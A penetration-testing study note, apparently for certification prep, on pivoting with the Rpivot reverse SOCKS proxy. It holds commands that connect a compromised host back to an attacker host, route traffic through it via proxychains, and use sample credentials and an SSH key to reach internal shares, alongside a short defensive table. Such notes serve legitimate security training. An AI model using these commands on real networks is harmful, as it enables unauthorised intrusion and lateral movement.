```markdown
---
tags:
  - cpts
  - penetration-testing
  - rpivot-web-server-pivoting
date: "2023-10-17"
status: complete
difficulty: intermediate
---

# Rpivot Web Server Pivoting

> **🎯 Objective:** Understand and utilize the Rpivot tool for web server pivoting.

---

## 📋 Overview

**Purpose:** Reverse SOCKS proxy for web server pivoting  
**Tool:** Rpivot - Python-based reverse SOCKS proxy  
**Mechanism:** Client connects back to server (reverse connection)  
**Use Case:** Access internal web servers through compromised hosts  
**Special Feature:** NTLM authentication support for corporate proxies  

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sS -Pn <target_ip>
```

### Service-Specific Enumeration
```bash
nmap -p 80,443,8080 --script=http-enum <target_ip>
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Unsecured web server | Information disclosure | High |
| Weak authentication mechanisms | Unauthorized access | Medium |
| Insecure file transfer protocols | Data leakage | Low |

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Web Server Access
```bash
proxychains curl http://<internal_webserver_ip>:80
```

### Attack Vector 2: NTLM Authentication Bypass
```bash
python2.7 client.py --server-ip <attack_host_ip> --server-port 9999 --ntlm-proxy-ip <proxy_server_ip> --ntlm-proxy-port 8081 --domain INLANEFREIGHT --username jdoe --password Password123!
```

### Attack Vector 3: Multiple Client Support
```bash
python2.7 client.py --server-ip <attack_host_ip> --server-port 9999
python2.7 client.py --server-ip <attack_host_ip> --server-port 9999
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
proxychains ssh -i id_rsa root@<internal_webserver_ip>
```

### Persistence & Lateral Movement
```bash
proxychains smbclient -U jdoe //172.16.5.135/Admin$
```

---

## 🗺️ Exam Mental Model

```text
Rpivot -> Python 2.7 -> Reverse SOCKS Proxy -> NTLM Support -> Web Server Access
```

> [!SUCCESS] Rpivot Rule of Thumb
> Use Rpivot for reverse connections to bypass inbound firewall restrictions.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Web server access through pivot host | Network traffic analysis | Implement strict firewall rules and monitor for unexpected outbound connections. |
| NTLM authentication bypass | Log monitoring | Enforce strong password policies and use multi-factor authentication. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Rpivot is a Python-based reverse SOCKS proxy tool.
> 2. It supports NTLM authentication for corporate proxies.
> 3. Use proxychains to route traffic through the SOCKS proxy.

---

## 🔗 Related Topics

- [[Web Server Enumeration]]
- [[NTLM Authentication Bypass]]
- [[Reverse Shell Techniques]]

---

## 🧪 Practice

- [ ] HTB Room: Rpivot Web Server Pivoting
- [ ] CTF Challenge: NTLM Proxy Bypass
- [ ] Reproduce exploit manually without tools
```